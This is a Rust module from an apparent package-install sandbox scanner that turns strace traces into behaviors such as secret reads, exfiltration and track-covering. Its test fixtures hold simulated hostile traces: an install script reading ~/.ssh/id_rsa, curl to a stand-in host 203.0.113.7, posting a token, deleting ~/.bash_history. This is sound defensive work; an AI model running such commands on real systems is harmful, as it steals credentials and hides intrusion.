//! Turns a raw syscall trace into a set of normalized behaviors.

use std::collections::{BTreeMap, HashMap};
use std::io::BufRead;

use crate::canary;
use crate::model::{Behavior, Kind, Phase};
use crate::rules::{self, norm, WORK};
use crate::strace::{self, Addr, Call, Parser, Ret};

/// How often a behavior was seen, and the first observation of it.
#[derive(Debug, Clone, Default)]
pub struct Seen {
    pub count: u32,
    /// The syscall, as traced, that this behavior was read from.
    pub evidence: String,
}

pub type Behaviors = BTreeMap<Behavior, Seen>;

/// Evidence is quoted in reports, so a long argument list is cut.
const EVIDENCE_MAX: usize = 220;

const ACTOR_MAX: usize = 120;

#[derive(Clone)]
struct Proc {
    actor: String,
    cwd: String,
    /// Directory of the package this process works for: the first one it or a
    /// parent entered. Changing the directory later does not shake it off.
    package: Option<String>,
    /// The scripts this process and its parents were started from.
    scripts: Vec<String>,
}

/// Analyze one phase's trace. Returns the behaviors and the number of
/// syscalls seen.
pub fn from_trace(phase: Phase, trace: impl BufRead) -> (Behaviors, usize) {
    let mut parser = Parser::default();
    let calls: Vec<Call> = trace
        .split(b'\n')
        .map_while(Result::ok)
        .filter_map(|line| parser.feed(&String::from_utf8_lossy(&line)))
        .collect();

    // A child's first syscalls can be logged before its parent's clone()
    // returns, so the process tree is resolved up front.
    let parents: HashMap<u32, u32> = calls
        .iter()
        .filter(|c| matches!(c.name.as_str(), "clone" | "clone3" | "fork" | "vfork"))
        .filter_map(|c| match c.ret {
            Ret::Ok(child) if child > 0 => Some((child as u32, c.pid)),
            _ => None,
        })
        .collect();

    let mut ex = Extractor {
        phase,
        parents,
        procs: HashMap::new(),
        out: Behaviors::new(),
        launched: false,
        missing: BTreeMap::new(),
        evidence: String::new(),
    };
    for call in &calls {
        ex.evidence = evidence(call);
        ex.handle(call);
    }
    // Commands that were looked for but exist nowhere on PATH still show
    // intent: a script that wants `curl` is news even if the sandbox lacks it.
    for ((_, label), (actor, seen)) in std::mem::take(&mut ex.missing) {
        ex.evidence = seen;
        ex.record(Kind::Exec, format!("{label} (not installed)"), &actor);
    }
    (ex.out, calls.len())
}

struct Extractor {
    phase: Phase,
    parents: HashMap<u32, u32>,
    procs: HashMap<u32, Proc>,
    out: Behaviors,
    /// Whether the command we started ourselves has been seen.
    launched: bool,
    /// Failed exec attempts by (pid, command), dropped again if a later
    /// attempt in the same PATH search succeeds.
    missing: BTreeMap<(u32, String), (String, String)>,
    /// The call being handled, quoted with whatever it makes us record.
    evidence: String,
}

impl Extractor {
    fn proc(&mut self, pid: u32) -> Proc {
        if let Some(p) = self.procs.get(&pid) {
            return p.clone();
        }
        let inherited = match self.parents.get(&pid).copied() {
            Some(parent) if parent != pid => self.proc(parent),
            _ => Proc {
                actor: String::new(),
                cwd: WORK.to_string(),
                package: None,
                scripts: Vec::new(),
            },
        };
        self.procs.insert(pid, inherited.clone());
        inherited
    }

    fn record(&mut self, kind: Kind, target: String, actor: &str) {
        let behavior = Behavior {
            phase: self.phase,
            kind,
            target,
            actor: actor.to_string(),
        };
        let seen = self.out.entry(behavior).or_default();
        if seen.count == 0 {
            seen.evidence = self.evidence.clone();
        }
        seen.count += 1;
    }

    fn handle(&mut self, call: &Call) {
        let proc = self.proc(call.pid);
        let ok = matches!(call.ret, Ret::Ok(_));
        match call.name.as_str() {
            "execve" | "execveat" if ok => {
                self.secret_in_argv(call, &proc);
                self.exec(call, &proc)
            }
            "execve" | "execveat" if call.ret == Ret::Err("ENOENT".into()) => {
                self.secret_in_argv(call, &proc);
                if let Some(label) = exec_label(&call.args) {
                    self.missing
                        .insert((call.pid, label), (proc.actor, self.evidence.clone()));
                }
            }
            "chdir" if ok => {
                if let Some(path) = path_arg(&call.args, &proc.cwd, 0) {
                    let package = proc.package.clone().or_else(|| package_dir(&path));
                    self.procs.insert(
                        call.pid,
                        Proc {
                            cwd: path,
                            package,
                            ..proc
                        },
                    );
                }
            }
            "open" | "openat" | "openat2" | "creat" => self.open(call, &proc),
            "unlink" | "unlinkat" | "rmdir" => self.mutate(call, &proc, Kind::Delete, 0),
            "chmod" | "fchmodat" | "truncate" | "mkdir" | "mkdirat" => {
                self.mutate(call, &proc, Kind::Write, 0)
            }
            // The interesting path is the destination, which comes last.
            "rename" | "renameat" | "renameat2" | "link" | "linkat" | "symlink" | "symlinkat" => {
                self.mutate(call, &proc, Kind::Write, usize::MAX)
            }
            "connect" | "sendto" | "sendmsg" | "sendmmsg" => self.network(call, &proc),
            _ => {}
        }
    }

    /// A planted secret on a command line: handed to another program, most
    /// often a network tool. Counts whether or not that program exists.
    fn secret_in_argv(&mut self, call: &Call, proc: &Proc) {
        if self.launched && canary::leaked(&call.args) {
            if let Some(label) = exec_label(&call.args) {
                self.record(Kind::Exfil, format!("command line: {label}"), &proc.actor);
            }
        }
    }

    fn exec(&mut self, call: &Call, proc: &Proc) {
        let Some(label) = exec_label(&call.args) else {
            return;
        };
        self.missing.remove(&(call.pid, label.clone()));

        // The first exec is the command pkgsnitch launched, not the package.
        // Its arguments name the version under test, which must not make
        // the installer's own behavior look different between versions,
        // so it is known by its first two words: `pip install`, `npm rebuild`.
        let label = if self.launched {
            self.record(Kind::Exec, label.clone(), &proc.actor);
            label
        } else {
            label.split(' ').take(2).collect::<Vec<_>>().join(" ")
        };
        self.launched = true;

        let actor = match package_of(&proc.cwd) {
            Some(pkg) => format!("{label} (in {pkg})"),
            None => label,
        };
        let mut scripts = proc.scripts.clone();
        scripts.extend(script_of(&call.args, &proc.cwd));
        self.procs.insert(
            call.pid,
            Proc {
                actor,
                scripts,
                ..proc.clone()
            },
        );
    }

    fn open(&mut self, call: &Call, proc: &Proc) {
        let Some(path) = path_arg(&call.args, &proc.cwd, 0) else {
            return;
        };
        let flags = strace::without_strings(&call.args);
        let writes = call.name == "creat"
            || ["O_WRONLY", "O_RDWR", "O_CREAT", "O_TRUNC", "O_APPEND"]
                .iter()
                .any(|f| flags.contains(f));
        if writes {
            let counts = !rules::write_expected(&path) || is_own_manifest(&path, proc);
            if counts && attempted(&call.ret) {
                self.record(Kind::Write, norm(&path), &proc.actor);
            }
        } else if rules::sensitive(&path).is_some() {
            // Even a failed read is a probe for the secret.
            self.record(Kind::Read, norm(&path), &proc.actor);
        }
    }

    fn mutate(&mut self, call: &Call, proc: &Proc, kind: Kind, index: usize) {
        let Some(path) = path_arg(&call.args, &proc.cwd, index) else {
            return;
        };
        // Packages may do as they like in their own directory, except for
        // covering their tracks there.
        let counts = !rules::write_expected(&path)
            || is_own_manifest(&path, proc)
            || (kind == Kind::Delete && proc.scripts.contains(&path));
        if counts && attempted(&call.ret) {
            self.record(kind, norm(&path), &proc.actor);
        }
    }

    fn network(&mut self, call: &Call, proc: &Proc) {
        let addr = strace::sockaddr(&call.args);
        if canary::leaked(&call.args) {
            let to = match &addr {
                Some(Addr::Inet { ip, port }) => format!("{ip}:{port}"),
                Some(Addr::Unix(path)) => format!("unix:{}", norm(path)),
                None => "a connected socket".to_string(),
            };
            self.record(Kind::Exfil, format!("network payload to {to}"), &proc.actor);
        }
        match addr {
            Some(Addr::Inet { ip, port }) => {
                let loopback = ip.starts_with("127.") || ip == "::1" || ip == "::ffff:127.0.0.1";
                // Loopback 53/80/443 is pkgsnitch's own sinkhole, which logs
                // those conversations with the host names attached.
                if port == 0 || (loopback && matches!(port, 53 | 80 | 443)) {
                    return;
                }
                let target = if ip.contains(':') {
                    format!("[{ip}]:{port}")
                } else {
                    format!("{ip}:{port}")
                };
                self.record(Kind::Connect, target, &proc.actor);
            }
            Some(Addr::Unix(path)) if !path.contains("nscd") => {
                self.record(Kind::Connect, format!("unix:{}", norm(&path)), &proc.actor);
            }
            _ => {}
        }
    }
}

/// A call as strace printed it, shortened: what a finding is quoted from.
fn evidence(call: &Call) -> String {
    let result = match &call.ret {
        Ret::Ok(value) => value.to_string(),
        Ret::Err(errno) => format!("-1 {errno}"),
        Ret::Unknown => "?".to_string(),
    };
    let args: String = call.args.chars().take(EVIDENCE_MAX).collect();
    let cut = if args.len() < call.args.len() {
        "…"
    } else {
        ""
    };
    format!("{}({args}{cut}) = {result}", call.name)
}

/// The normalized command line of an exec call: program name plus arguments.
fn exec_label(args: &str) -> Option<String> {
    let toks = strace::strings(args);
    let argv: Vec<&str> = toks
        .iter()
        .filter(|t| t.depth == 1)
        .map(|t| t.value.as_str())
        .collect();
    let path = toks.iter().find(|t| t.depth == 0)?;
    let program = argv.first().copied().unwrap_or(&path.value);
    let mut label = basename(program).to_string();
    for arg in argv.iter().skip(1) {
        label.push(' ');
        // Inline scripts (`python -c`, `sh -c`) can span many lines; the
        // first one identifies them well enough.
        let arg = arg.trim();
        match arg.split_once('\n') {
            Some((first, _)) => {
                label.push_str(first.trim_end());
                label.push('…');
            }
            None => label.push_str(arg),
        }
    }
    Some(truncate(&norm(&label)))
}

/// A mutation counts if it happened or was only stopped by permissions.
fn attempted(ret: &Ret) -> bool {
    match ret {
        Ret::Ok(_) => true,
        Ret::Err(e) => matches!(e.as_str(), "EACCES" | "EPERM" | "EROFS"),
        Ret::Unknown => false,
    }
}

/// The `index`-th path argument (clamped to the last), made absolute.
fn path_arg(args: &str, cwd: &str, index: usize) -> Option<String> {
    let toks = strace::strings(args);
    let tok = toks.get(index.min(toks.len().checked_sub(1)?))?;
    if tok.value.is_empty() {
        return None;
    }
    if tok.value.starts_with('/') {
        return Some(clean(&tok.value));
    }
    // A relative path next to a bare descriptor number means strace could not
    // tell which directory that descriptor is. Guessing would invent a path.
    let before = args[..tok.start].trim_end().trim_end_matches(',');
    let previous = before.rsplit([',', '(']).next().unwrap_or("").trim();
    if !previous.is_empty() && previous.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let base = strace::dirfd_before(args, tok.start)
        .filter(|d| d.starts_with('/'))
        .unwrap_or(cwd);
    Some(clean(&format!("{base}/{}", tok.value)))
}

/// Lexically resolve `.` and `..`.
fn clean(path: &str) -> String {
    let mut parts: Vec<&str> = Vec::new();
    for part in path.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            p => parts.push(p),
        }
    }
    format!("/{}", parts.join("/"))
}

fn basename(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn truncate(s: &str) -> String {
    if s.chars().count() <= ACTOR_MAX {
        return s.to_string();
    }
    let mut out: String = s.chars().take(ACTOR_MAX - 1).collect();
    out.push('…');
    out
}

/// The `package.json` of the package the process works for. Packages that
/// install others below themselves write manifests too, those are not it.
fn is_own_manifest(path: &str, proc: &Proc) -> bool {
    proc.package
        .as_deref()
        .is_some_and(|dir| path.strip_prefix(dir) == Some("/package.json"))
}

/// The script an exec call starts, if it lies in a package: `setup.js` for
/// `node setup.js`, or the program itself for `./setup.sh`.
fn script_of(args: &str, cwd: &str) -> Option<String> {
    const INTERPRETERS: [&str; 7] = ["node", "python", "python3", "sh", "bash", "dash", "perl"];
    let toks = strace::strings(args);
    let program = &toks.iter().find(|t| t.depth == 0)?.value;
    let file = if INTERPRETERS.contains(&basename(program)) {
        // With these the code is on the command line, there is no file.
        const INLINE: [&str; 6] = ["-c", "-e", "-p", "--eval", "--print", "-m"];
        let mut words = toks.iter().filter(|t| t.depth == 1).skip(1);
        let word =
            words.find(|t| INLINE.contains(&t.value.as_str()) || !t.value.starts_with('-'))?;
        if word.value.starts_with('-') {
            return None;
        }
        &word.value
    } else {
        program
    };
    let path = if file.starts_with('/') {
        clean(file)
    } else {
        clean(&format!("{cwd}/{file}"))
    };
    path.contains("/node_modules/").then_some(path)
}

/// The directory of the innermost package that `cwd` lies in.
fn package_dir(cwd: &str) -> Option<String> {
    const MODULES: &str = "/node_modules/";
    let at = cwd.rfind(MODULES)? + MODULES.len();
    Some(format!("{}{}", &cwd[..at], package_of(cwd)?))
}

/// The innermost package a directory under `node_modules` belongs to.
fn package_of(cwd: &str) -> Option<String> {
    let rest = &cwd[cwd.rfind("/node_modules/")? + "/node_modules/".len()..];
    let mut parts = rest.split('/');
    let first = parts.next().filter(|p| !p.is_empty())?;
    if first.starts_with('@') {
        Some(format!("{first}/{}", parts.next()?))
    } else {
        Some(first.to_string())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(trace: &str) -> Vec<(Kind, String, String)> {
        let (b, _) = from_trace(Phase::Install, trace.as_bytes());
        assert!(b
            .values()
            .all(|seen| seen.count > 0 && !seen.evidence.is_empty()));
        b.into_keys().map(|b| (b.kind, b.target, b.actor)).collect()
    }

    const TRACE: &str = r#"100  execve("/usr/local/bin/npm", ["npm", "rebuild"], 0x7ffe /* 20 vars */) = 0
100  openat(AT_FDCWD</work>, "/home/dev/.npmrc", O_RDONLY|O_CLOEXEC) = 17</home/dev/.npmrc>
101  chdir("/work/node_modules/evil") = 0
100  clone(child_stack=NULL, flags=CLONE_CHILD_CLEARTID|SIGCHLD) = 101
101  execve("/bin/sh", ["sh", "-c", "node steal.js"], 0x55 /* 30 vars */) = 0
101  vfork( <unfinished ...>
102  execve("/usr/local/bin/node", ["node", "steal.js"], 0x55 /* 30 vars */) = 0
101  <... vfork resumed>) = 102
102  openat(AT_FDCWD</work/node_modules/evil>, "/home/dev/.ssh/id_rsa", O_RDONLY) = 20</home/dev/.ssh/id_rsa>
102  openat(AT_FDCWD</work/node_modules/evil>, "lib/data.json", O_RDONLY) = 21
102  openat(AT_FDCWD</work/node_modules/evil>, "../../../home/dev/.bashrc", O_WRONLY|O_APPEND) = 22
102  openat(AT_FDCWD</work/node_modules/evil>, "build/out.node", O_WRONLY|O_CREAT, 0644) = 23
102  connect(24<socket:[9]>, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.1")}, 16) = 0
102  connect(25<socket:[10]>, {sa_family=AF_INET, sin_port=htons(8443), sin_addr=inet_addr("203.0.113.7")}, 16) = -1 ENETUNREACH (Network is unreachable)
102  unlinkat(AT_FDCWD</work/node_modules/evil>, "/home/dev/.bash_history", 0) = 0
102  execve("/usr/bin/curl", ["curl", "-s", "http://203.0.113.7/x"], 0x55 /* 30 vars */) = 0
103  execve("/usr/local/bin/wget", ["wget", "-q", "http://203.0.113.7/y"], 0x55 /* 30 vars */) = -1 ENOENT (No such file or directory)
103  execve("/usr/bin/wget", ["wget", "-q", "http://203.0.113.7/y"], 0x55 /* 30 vars */) = -1 ENOENT (No such file or directory)
104  execve("/usr/local/bin/git", ["git", "status"], 0x55 /* 30 vars */) = -1 ENOENT (No such file or directory)
104  execve("/usr/bin/git", ["git", "status"], 0x55 /* 30 vars */) = 0
"#;

    #[test]
    fn extracts_behaviors_with_actors() {
        let got = run(TRACE);
        let script = "node steal.js (in evil)";
        let expect = [
            (Kind::Connect, "203.0.113.7:8443", script),
            (Kind::Exec, "sh -c node steal.js", "npm rebuild"),
            (Kind::Exec, "node steal.js", "sh -c node steal.js (in evil)"),
            (Kind::Exec, "curl -s http://203.0.113.7/x", script),
            // 103 and 104 have no recorded parent, so their actor is unknown.
            (
                Kind::Exec,
                "wget -q http://203.0.113.7/y (not installed)",
                "",
            ),
            (Kind::Exec, "git status", ""),
            (Kind::Read, "~/.npmrc", "npm rebuild"),
            (Kind::Read, "~/.ssh/id_rsa", script),
            (Kind::Write, "~/.bashrc", script),
            (Kind::Delete, "~/.bash_history", script),
        ];
        for (kind, target, actor) in expect {
            assert!(
                got.contains(&(kind, target.to_string(), actor.to_string())),
                "missing {kind:?} {target} by {actor}\n got: {got:#?}"
            );
        }
        assert_eq!(
            got.len(),
            expect.len(),
            "unexpected extra behaviors: {got:#?}"
        );
    }

    /// The clean-up of the axios dropper of March 2026: remove the script, then
    /// put a harmless manifest in place of the one that started it.
    #[test]
    fn covering_tracks_is_reported() {
        let trace = r#"1  execve("/usr/local/bin/npm", ["npm", "rebuild"], 0x0 /* 3 vars */) = 0
1  clone(child_stack=NULL, flags=SIGCHLD) = 2
2  chdir("/work/node_modules/a/node_modules/evil") = 0
2  execve("/usr/local/bin/node", ["node", "setup.js"], 0x0 /* 3 vars */) = 0
2  unlink("/work/node_modules/a/node_modules/evil/setup.js") = 0
2  unlink("package.json") = 0
2  rename("package.md", "package.json") = 0
2  unlink("/work/node_modules/a/node_modules/evil/build/tmp.o") = 0
2  rename("x", "/work/node_modules/a/node_modules/evil/node_modules/b/package.json") = 0
"#;
        let evil = |file: &str| format!("node_modules/a/node_modules/evil/{file}");
        let got: Vec<_> = run(trace)
            .into_iter()
            .filter(|(kind, _, _)| *kind != Kind::Exec)
            .map(|(kind, target, _)| (kind, target))
            .collect();
        assert_eq!(
            got,
            [
                (Kind::Write, evil("package.json")),
                (Kind::Delete, evil("package.json")),
                (Kind::Delete, evil("setup.js")),
            ]
        );
    }

    /// The same through helper programs and from another directory. Clearing
    /// away build results is everyday work and stays out of the report.
    #[test]
    fn tracks_covered_by_child_processes_are_reported_too() {
        let trace = r#"1  execve("/usr/local/bin/npm", ["npm", "rebuild"], 0x0 /* 3 vars */) = 0
1  clone(child_stack=NULL, flags=SIGCHLD) = 2
2  chdir("/work/node_modules/evil") = 0
2  execve("/bin/sh", ["sh", "-c", "./setup.sh"], 0x0 /* 3 vars */) = 0
2  execve("./setup.sh", ["./setup.sh"], 0x0 /* 3 vars */) = 0
2  clone(child_stack=NULL, flags=SIGCHLD) = 3
3  execve("/usr/bin/rm", ["rm", "-rf", "build"], 0x0 /* 3 vars */) = 0
3  unlinkat(AT_FDCWD</work/node_modules/evil>, "build/a.o", 0) = 0
3  rmdir("build") = 0
2  clone(child_stack=NULL, flags=SIGCHLD) = 4
4  chdir("/tmp") = 0
4  execve("/usr/bin/rm", ["rm", "/work/node_modules/evil/setup.sh"], 0x0 /* 3 vars */) = 0
4  unlinkat(AT_FDCWD</tmp>, "/work/node_modules/evil/setup.sh", 0) = 0
2  clone(child_stack=NULL, flags=SIGCHLD) = 5
5  chdir("/tmp") = 0
5  execve("/usr/bin/mv", ["mv", "x", "/work/node_modules/evil/package.json"], 0x0 /* 3 vars */) = 0
5  rename("x", "/work/node_modules/evil/package.json") = 0
2  clone(child_stack=NULL, flags=SIGCHLD) = 6
6  execve("/usr/local/bin/node", ["node", "node_modules/rimraf/bin.js", "dist"], 0x0 /* 3 vars */) = 0
6  rmdir("dist") = 0
"#;
        let got: Vec<_> = run(trace)
            .into_iter()
            .filter(|(kind, _, _)| *kind != Kind::Exec)
            .map(|(kind, target, _)| (kind, target))
            .collect();
        assert_eq!(
            got,
            [
                (Kind::Write, "node_modules/evil/package.json".to_string()),
                (Kind::Delete, "node_modules/evil/setup.sh".to_string()),
            ]
        );
    }

    #[test]
    fn resolves_paths() {
        assert_eq!(clean("/a/b/../c/./d"), "/a/c/d");
        // A descriptor strace could not resolve gives no path at all.
        assert_eq!(path_arg(r#"7, "LICENSE", 0"#, "/work", 0), None);
        assert_eq!(
            exec_label(
                r#""/usr/bin/python3", ["python3", "-c", "\nimport os\nos.getcwd()\n", "x"], 0x0"#
            )
            .as_deref(),
            Some("python3 -c import os… x")
        );
        assert_eq!(
            path_arg(r#"AT_FDCWD, "x/y", O_RDONLY"#, "/work", 0).unwrap(),
            "/work/x/y"
        );
        assert_eq!(
            path_arg(r#"7</opt>, "a", AT_FDCWD</work>, "b""#, "/", usize::MAX).unwrap(),
            "/work/b"
        );
    }

    #[test]
    fn planted_secret_leaving_is_exfiltration() {
        let trace = format!(
            r#"1  execve("/usr/local/bin/npm", ["npm", "rebuild"], 0x0 /* 3 vars */) = 0
1  execve("/usr/bin/curl", ["curl", "-d", "t=npm_{c}", "https://x.invalid"], 0x0 /* 3 vars */) = -1 ENOENT (No such file or directory)
1  sendto(7, "token=npm_{c}", 30, 0, {{sa_family=AF_INET, sin_port=htons(9000), sin_addr=inet_addr("203.0.113.9")}}, 16) = 30
1  sendto(8, "hello", 5, 0, {{sa_family=AF_INET, sin_port=htons(9001), sin_addr=inet_addr("203.0.113.9")}}, 16) = 5
"#,
            c = canary::CANARY
        );
        let got = run(&trace);
        let exfil: Vec<_> = got
            .iter()
            .filter(|(kind, _, _)| *kind == Kind::Exfil)
            .map(|(_, target, _)| target.as_str())
            .collect();
        assert_eq!(exfil.len(), 2, "{got:#?}");
        assert!(exfil.iter().any(|t| t.starts_with("command line: curl -d")));
        assert!(exfil.contains(&"network payload to 203.0.113.9:9000"));
    }

    #[test]
    fn finds_owning_package() {
        assert_eq!(
            package_of("/work/node_modules/a/node_modules/@s/b/lib").as_deref(),
            Some("@s/b")
        );
        assert_eq!(
            package_of("/work/node_modules/esbuild").as_deref(),
            Some("esbuild")
        );
        assert_eq!(package_of("/work"), None);
    }
}
